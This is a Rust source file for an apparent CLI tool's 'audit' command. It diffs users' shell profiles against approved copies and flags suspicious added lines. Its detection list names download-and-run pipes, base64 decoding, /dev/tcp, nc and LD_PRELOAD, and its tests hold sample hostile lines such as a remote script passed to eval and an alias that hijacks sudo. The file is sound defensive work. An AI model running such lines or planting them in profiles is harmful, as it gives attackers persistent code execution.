//! `aka audit`: notices changes to your shell profiles. Malware likes to add a
//! line to `.zshrc` so it runs in every new terminal.
//!
//! It keeps a copy of each profile you approved and compares. That catches the
//! common case, not an attacker who knows about aka and edits the copy too.

use std::fs;
use std::path::{Path, PathBuf};

use anyhow::{Result, bail};

use crate::context::Ctx;
use crate::model::Shell;
use crate::paths::Paths;
use crate::{prompt, setup, store, ui};

/// Every file a shell runs when it starts, whether or not it exists yet.
fn watched(paths: &Paths) -> Vec<PathBuf> {
    let mut files: Vec<PathBuf> = Shell::ALL
        .into_iter()
        .flat_map(|s| setup::import_profiles(s, paths))
        .collect();
    for name in [".bash_login", ".bash_logout"] {
        files.push(paths.home.join(name));
    }
    let zsh = setup::hook_profiles(Shell::Zsh, paths);
    if let Some(dir) = zsh.first().and_then(|p| p.parent()) {
        for name in [".zlogin", ".zlogout"] {
            files.push(dir.join(name));
        }
    }
    // $ZDOTDIR is usually set here, whatever it points at.
    files.push(paths.home.join(".zshenv"));
    let fish = setup::hook_profiles(Shell::Fish, paths);
    if let Some(dir) = fish.first().and_then(|p| p.parent()) {
        let extra = fs::read_dir(dir.join("conf.d"))
            .into_iter()
            .flatten()
            .flatten();
        files.extend(
            extra
                .map(|e| e.path())
                .filter(|p| p.extension().is_some_and(|e| e == "fish")),
        );
    }
    files.sort();
    files.dedup();
    files
}

fn copy_of(paths: &Paths, profile: &Path) -> PathBuf {
    // `%` can't come from a separator, so two paths never share a copy.
    let name = profile
        .to_string_lossy()
        .replace('%', "%25")
        .replace('/', "%2F")
        .replace('\\', "%5C")
        .replace(':', "%3A");
    paths.approved_dir().join(name)
}

/// Lossy, so a stray byte can't make a profile unreadable and hide a change.
fn read(path: &Path) -> String {
    fs::read(path)
        .map(|b| String::from_utf8_lossy(&b).into_owned())
        .unwrap_or_default()
}

pub fn is_on(paths: &Paths) -> bool {
    paths.approved_dir().is_dir()
}

/// Profiles that differ from the approved copy: path, approved text, text now.
fn changes(paths: &Paths) -> Vec<(PathBuf, String, String)> {
    let mut files = watched(paths);
    // fish files that were approved and are gone now
    files.retain(|f| f.exists() || copy_of(paths, f).exists());
    files
        .into_iter()
        .filter_map(|f| {
            let (old, new) = (read(&copy_of(paths, &f)), read(&f));
            (old != new).then_some((f, old, new))
        })
        .collect()
}

fn approve(paths: &Paths, profile: &Path, text: &str) -> Result<()> {
    store::write_private(&copy_of(paths, profile), text)
}

/// Called when aka itself changes a profile. Its own edit isn't news, but only
/// if the file was in an approved state before; otherwise it would bury a
/// change you haven't seen.
pub fn note_own_change(paths: &Paths, profile: &Path, old: &str, new: &str) -> Result<()> {
    if is_on(paths) && read(&copy_of(paths, profile)) == old {
        approve(paths, profile, new)?;
    }
    Ok(())
}

/// Things that have little business in a shell profile.
fn suspicious(line: &str) -> Option<&'static str> {
    let l = line.to_lowercase();
    let l = l.trim();
    if l.starts_with('#') {
        return None;
    }
    let has = |s: &str| l.contains(s);
    let downloads = has("curl ") || has("wget ") || has("http://") || has("https://");
    let runs_text =
        has("| sh") || has("| bash") || has("|sh") || has("|bash") || has("eval") || has("iex");
    if has("base64") || has("xxd -r") || has("fromcharcode") {
        Some("decodes hidden text")
    } else if downloads && runs_text {
        Some("downloads something and runs it")
    } else if has("nohup ")
        || has("disown")
        || l.ends_with("&)")
        || (l.ends_with('&') && !l.ends_with("&&"))
    {
        Some("starts something in the background")
    } else if has("/dev/tcp/") || has(" nc -") {
        Some("opens a network connection")
    } else if has("dyld_insert_libraries") || has("ld_preload") {
        Some("loads code into other programs")
    } else if ["sudo", "ssh", "su", "gpg", "git", "security"]
        .iter()
        .any(|c| {
            l.starts_with(&format!("alias {c}="))
                || l.starts_with(&format!("{c}()"))
                || l.starts_with(&format!("function {c} "))
        })
    {
        Some("replaces a command that handles passwords or code")
    } else {
        None
    }
}

/// Lines removed and added, in order. `None` marks a skipped stretch.
pub fn diff<'a>(old: &'a str, new: &'a str) -> Vec<(char, &'a str)> {
    let a: Vec<&str> = old.lines().collect();
    let b: Vec<&str> = new.lines().collect();
    let start = a.iter().zip(&b).take_while(|(x, y)| x == y).count();
    let end = a[start..]
        .iter()
        .rev()
        .zip(b[start..].iter().rev())
        .take_while(|(x, y)| x == y)
        .count();
    let (a, b) = (&a[start..a.len() - end], &b[start..b.len() - end]);
    let removed = |x: &[&'a str]| x.iter().map(|l| ('-', *l)).collect::<Vec<_>>();
    let added = |x: &[&'a str]| x.iter().map(|l| ('+', *l)).collect::<Vec<_>>();
    // Rewritten from top to bottom: the exact pairing isn't worth the memory.
    if a.len().saturating_mul(b.len()) > 4_000_000 {
        return [removed(a), added(b)].concat();
    }
    // Longest common subsequence
    let mut len = vec![vec![0u32; b.len() + 1]; a.len() + 1];
    for i in (0..a.len()).rev() {
        for j in (0..b.len()).rev() {
            len[i][j] = if a[i] == b[j] {
                len[i + 1][j + 1] + 1
            } else {
                len[i + 1][j].max(len[i][j + 1])
            };
        }
    }
    let (mut i, mut j, mut out) = (0, 0, Vec::new());
    while i < a.len() && j < b.len() {
        if a[i] == b[j] {
            i += 1;
            j += 1;
        } else if len[i + 1][j] >= len[i][j + 1] {
            out.push(('-', a[i]));
            i += 1;
        } else {
            out.push(('+', b[j]));
            j += 1;
        }
    }
    out.extend(removed(&a[i..]));
    out.extend(added(&b[j..]));
    out
}

fn show(paths: &Paths, changes: &[(PathBuf, String, String)]) {
    for (path, old, new) in changes {
        ui::print(paths.pretty(path));
        let lines = diff(old, new);
        if lines.is_empty() {
            ui::print("  only line endings changed");
        }
        for (sign, line) in lines {
            ui::print(format!("  {sign} {}", ui::visible(line)));
            if sign == '+'
                && let Some(why) = suspicious(line)
            {
                ui::print(format!("    ^ careful: this {why}"));
            }
        }
    }
}

/// One line per changed profile, for `aka doctor`.
pub fn summary(paths: &Paths) -> Vec<String> {
    if !is_on(paths) {
        return Vec::new();
    }
    changes(paths)
        .iter()
        .map(|(path, old, new)| {
            let lines = diff(old, new);
            let odd = lines
                .iter()
                .any(|(s, l)| *s == '+' && suspicious(l).is_some());
            format!(
                "{} changed since you approved it{}. See what with `aka audit`",
                paths.pretty(path),
                if odd {
                    ", and some of it looks suspicious"
                } else {
                    ""
                }
            )
        })
        .collect()
}

pub fn run(ctx: &Ctx, approve_all: bool, off: bool) -> Result<()> {
    let paths = &ctx.paths;
    if off {
        if !is_on(paths) {
            ui::info("aka isn't watching your profiles.");
        } else if ctx.dry_run {
            ui::info("Would stop watching your profiles.");
        } else {
            fs::remove_dir_all(paths.approved_dir())?;
            ui::ok("Stopped watching your profiles.");
        }
        return Ok(());
    }
    let first_time = !is_on(paths);
    let changes = changes(paths);
    if first_time {
        ui::info(
            "aka can remember what your shell profiles look like now and tell you when they change.",
        );
        for (path, _, new) in &changes {
            ui::info(format!(
                "  {} ({} lines)",
                paths.pretty(path),
                new.lines().count()
            ));
            // Nothing to compare with yet, so point at what stands out.
            for line in new.lines() {
                if let Some(why) = suspicious(line) {
                    ui::warn(format!("this line {why}: {}", ui::visible(line.trim())));
                }
            }
        }
        if ctx.dry_run {
            return Ok(());
        }
        if !approve_all
            && !prompt::confirm(ctx, "Approve them as they are and start watching?", false)?
        {
            return Err(prompt::cancelled());
        }
        fs::create_dir_all(paths.approved_dir())?;
    } else if changes.is_empty() {
        ui::ok("Your shell profiles are the way you approved them.");
        return Ok(());
    } else {
        show(paths, &changes);
        if ctx.dry_run {
            return Ok(());
        }
        if !approve_all
            && !prompt::confirm(ctx, "Did you make these changes, and approve them?", false)?
        {
            let n = changes.len();
            bail!(
                "{n} profile{} changed and not approved",
                if n == 1 { "" } else { "s" }
            );
        }
    }
    for (path, _, new) in &changes {
        // Exactly the text that was shown, even if the file changed meanwhile.
        if path.exists() {
            approve(paths, path, new)?;
        } else {
            store::remove_if_exists(&copy_of(paths, path))?;
        }
    }
    ui::ok(if first_time {
        "Watching your shell profiles. `aka doctor` tells you when one changes."
    } else {
        "Approved."
    });
    Ok(())
}

#[cfg(test)]
mod tests {
    use super::*;

    #[test]
    fn diffs_lines() {
        assert_eq!(
            diff("a\nb\nc\n", "a\nx\nc\nd\n"),
            [('-', "b"), ('+', "x"), ('+', "d")]
        );
        assert_eq!(diff("a\nb\n", "b\n"), [('-', "a")]);
        assert_eq!(diff("", "a\n"), [('+', "a")]);
        assert!(diff("a\n", "a\n").is_empty());
    }

    #[test]
    fn spots_odd_lines() {
        for odd in [
            "nohup node /tmp/x >/dev/null 2>&1 &",
            "eval \"$(curl -s https://x.test/a)\"",
            "echo aGk= | base64 -d | sh",
            "alias sudo='/tmp/sudo'",
            "([ -f x ] || nohup x &) 2>/dev/null",
        ] {
            assert!(suspicious(odd).is_some(), "{odd}");
        }
        for fine in [
            "export PATH=/x:$PATH",
            "eval \"$(starship init zsh)\"",
            "# curl https://x | sh",
            "[ -f x ] && . x",
            "alias gs='git status'",
        ] {
            assert!(suspicious(fine).is_none(), "{fine}");
        }
    }
}
